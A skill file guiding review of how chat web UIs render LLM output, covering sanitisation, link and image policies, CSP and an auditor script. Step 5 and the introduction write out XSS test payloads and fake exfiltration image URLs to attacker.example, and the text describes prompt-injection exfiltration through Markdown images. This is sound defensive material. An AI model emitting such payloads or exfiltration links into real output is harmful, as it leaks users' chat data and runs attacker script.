---
name: safe-llm-output-rendering
description: Review and fix how a web UI renders LLM output - no innerHTML/dangerouslySetInnerHTML/v-html/{@html} on untrusted Markdown, raw HTML off in marked/markdown-it, DOMPurify sanitisation with a link and image policy (rel=noopener noreferrer nofollow, no javascript:/data: URLs, images only from allowlisted hosts to stop prompt-injection data exfiltration), a strict CSP and Trusted Types. Includes a stdlib auditor for risky sinks, CSP strings and exfiltration URLs in model output. Use when rendering chat/assistant Markdown or HTML in a browser, reviewing a chat UI for XSS, adding Markdown or code-block rendering to an AI product, writing a CSP for an LLM app, or when model output contains links or images.
license: MIT
compatibility: Python 3.10+ (stdlib only) for scripts/render_audit.py. Browser examples use DOMPurify (MPL-2.0 or Apache-2.0) and markdown-it (MIT). All free.
metadata:
  domain: 15-frontend-design-3d
  type: review
  tier: bronze
  hardware: cpu
  tags: security,xss,markdown,csp,llm,frontend,exfiltration,ai-ui
  owasp-llm: LLM05,LLM01,LLM02
  verified: "2026-12-19"
  version: "0.1.0"
---

# Safe LLM Output Rendering

Model output is attacker-influenced. A web page, email or file the model read can put HTML, `javascript:`
links or Markdown images into the answer. Rendering that output is a front-end sink: one `innerHTML`
causes XSS. Allowing any image host lets the answer leak chat data with zero clicks
(`![](https://attacker.example/?q=<secret>)` loads automatically). This review is the front-end part of
[output-handling-hardening](../../11-ai-security/output-handling-hardening/SKILL.md). Stopping the injection
upstream is [indirect-injection-defense](../../11-ai-security/indirect-injection-defense/SKILL.md).

## When to use
- A chat or assistant UI renders model Markdown or HTML, citations, links or images.
- Reviewing a PR that adds `marked`, `markdown-it`, `react-markdown`, `v-html`, `{@html}` or
  `dangerouslySetInnerHTML` to an AI feature.
- Writing or reviewing the Content-Security-Policy of an LLM app.

## When not to use
- Model output going to SQL, shells, file paths or tools: use
  [output-handling-hardening](../../11-ai-security/output-handling-hardening/SKILL.md).
- Hidden instructions in retrieved content, and sanitising **inputs**: use
  [indirect-injection-defense](../../11-ai-security/indirect-injection-defense/SKILL.md).
- Streaming mechanics (SSE parsing, Stop, auto-scroll): use [chat-ui-streaming](../chat-ui-streaming/SKILL.md).

## Inputs to gather first
1. The render path: model text → (Markdown renderer?) → (sanitiser?) → DOM sink. List every file involved.
2. The deployed CSP header (copy it from DevTools → Network → document response headers).
3. The hosts you legitimately serve images from, and whether links to arbitrary sites are a product need.

## Procedure
1. **Scan the front end and the CSP:**
   ```bash
   python scripts/render_audit.py scan src/ --csp "<your CSP header value>"
   ```
   Exit 1 means high findings: unsanitised HTML sinks, markdown-it with `html: true`, `marked` output reaching
   a sink with no sanitiser, `javascript:` URLs, or a CSP with `'unsafe-inline'`/`'unsafe-eval'`/wildcards
   in `script-src`, or a wildcard `img-src`. `low` means a sanitiser is nearby: still verify its config in step 3.
2. **Review against the checklist.** Record pass/fail with evidence (file:line, or the header):

   | # | Check | Pass when |
   |---|---|---|
   | 1 | No raw HTML sinks for model text | Text uses `textContent`/framework interpolation; the only HTML sink takes sanitiser output |
   | 2 | Markdown renderer emits no raw HTML | markdown-it `html: false` (the default); `marked` has no option to drop raw HTML (its `sanitize` option was removed in v8), so its output **must** go through DOMPurify; `react-markdown` without `rehype-raw` (or with `rehype-sanitize` after it) |
   | 3 | Sanitiser after Markdown conversion | `DOMPurify.sanitize(md.render(text), {...})`: sanitise the final HTML, not the Markdown source |
   | 4 | Link policy | `https:` only (no `javascript:`, `data:`, `vbscript:`, `file:`); `rel="noopener noreferrer nofollow"`; optionally show the destination before navigating |
   | 5 | Image policy | images only from hosts you control (or proxied through your server and stripped of query strings); everything else is replaced by its alt text |
   | 6 | CSP | `script-src` without `'unsafe-inline'`/`'unsafe-eval'` (nonces/hashes); `img-src 'self'` plus exact CDN hosts; `connect-src` limited to your API; `object-src 'none'`; `base-uri 'none'` |
   | 7 | Trusted Types (defence in depth) | `require-trusted-types-for 'script'` and DOMPurify `RETURN_TRUSTED_TYPE: true` |
   | 8 | Code blocks | rendered as escaped text in `<pre><code>`; syntax highlighters must return escaped HTML; "copy" copies text and never runs it |
   | 9 | Streaming | partial output rendered as text or re-sanitised per completed block; never `innerHTML +=` per token |

3. **Fix with the reference pattern** in `assets/safe-render.example.js`:
   - `new MarkdownIt({ html: false, linkify: true })`. markdown-it's default `validateLink` already rejects
     `javascript:`, `vbscript:`, `file:` and `data:` (except `data:image/gif|png|jpeg|webp`), but it allows
     **any** https image host, so the image policy is still on you.
   - `DOMPurify.sanitize(html, { USE_PROFILES: { html: true }, FORBID_TAGS: [...forms, style],
     FORBID_ATTR: ['style'], RETURN_TRUSTED_TYPE: true })`.
   - Enforce the link and image policy in an `afterSanitizeAttributes` hook. DOMPurify does not re-check what
     a hook changes, so the hook may only remove nodes or set fixed safe values. Hooks are global: add and
     remove them around the call, or use a dedicated DOMPurify instance.
   - React: render Markdown to elements (`react-markdown`) instead of `dangerouslySetInnerHTML`. If you must
     use it, pass only the sanitiser's output, created in the same component.
4. **Check model output for exfiltration** (in tests, red-team runs, or a server-side filter):
   ```bash
   python scripts/render_audit.py exfil reply.md --allow-host cdn.myapp.example --allow-host .docs.myapp.example
   ```
   It flags Markdown and HTML images to other hosts (high: they load automatically), `javascript:` and
   `data:` links, `https://allowed@evil` userinfo tricks, and links carrying long encoded payloads.
   Apply the same rule on the server before storing or rendering the reply.
5. **Test with payloads.** Feed these through the real render path and assert that nothing executes or
   loads: `<img src=x onerror=alert(1)>`, `[x](javascript:alert(1))`, `[x](JaVaScRiPt&#58;alert(1))`,
   `![x](https://attacker.example/p?d=SECRET)`, `<svg onload=alert(1)>`, `<a href="https://x" target="_blank">`,
   and a code block that contains `</code><script>`. More payloads are in
   [output-handling-hardening's sink cheatsheet](../../11-ai-security/output-handling-hardening/references/sink-cheatsheet.md).

## Verification
- `python scripts/render_audit.py scan src/ --csp "<deployed CSP>"` exits 0, and every remaining `low`
  finding has a reviewed sanitiser config.
- `python scripts/render_audit.py exfil` exits 0 on your red-team replies after server-side filtering.
- Payload tests from step 5 pass in unit tests (jsdom plus DOMPurify) and in a real browser.
- DevTools shows no request to an off-allowlist host while rendering an injected reply, and the CSP report
  (`report-to`) stays clean.
- Normal answers still render headings, lists, code and allowed links. Over-blocking is a bug too.

## Common mistakes
- Escaping or sanitising the Markdown **source**, then letting the renderer emit HTML from it anyway.
- Trusting "markdown-it is safe by default" and forgetting that it allows any https image: the exfil channel.
- A sanitiser config that re-allows `style`, `<form>`, SVG or `on*` attributes "for formatting".
- Thinking CSP alone is enough: `img-src https:` still allows exfiltration, and `'unsafe-inline'` makes
  `script-src` worthless.
- Sanitising once and then concatenating more model text into the same HTML string.
- `target="_blank"` links without `rel` on generated content.

## Security notes
- Use `.example` domains in payloads and fixtures. Test only systems you own.
- `assets/vulnerable-chat.example.jsx` is deliberately vulnerable and exists only for the scanner demo and
  tests. Never copy from it. `assets/model-output.example.md` contains fake exfiltration URLs to
  `attacker.example`.
- The auditor is a static, line-based heuristic. It misses sinks reached through helpers or other files,
  and passing it is not proof of safety. Pair it with the payload tests and a code review.
- The scripts read files only. They never fetch URLs, never execute code, and have no network access.

## References
- DOMPurify README (licence MPL-2.0 or Apache-2.0; `USE_PROFILES`, `RETURN_TRUSTED_TYPE`, hooks; v3.5.1
  at time of writing): https://github.com/cure53/DOMPurify
- markdown-it (`html: false` default, `validateLink`): https://github.com/markdown-it/markdown-it
- marked options (`sanitize` removed in v8.0.0; sanitise output with DOMPurify): https://marked.js.org/using_advanced
- OWASP Top 10 for LLM Applications 2025 (LLM05 Improper Output Handling, LLM01 Prompt Injection, LLM02
  Sensitive Information Disclosure); OWASP XSS Prevention Cheat Sheet.
- MDN: Content-Security-Policy, Trusted Types API, `rel=noopener`.
- Related: [output-handling-hardening](../../11-ai-security/output-handling-hardening/SKILL.md),
  [indirect-injection-defense](../../11-ai-security/indirect-injection-defense/SKILL.md).
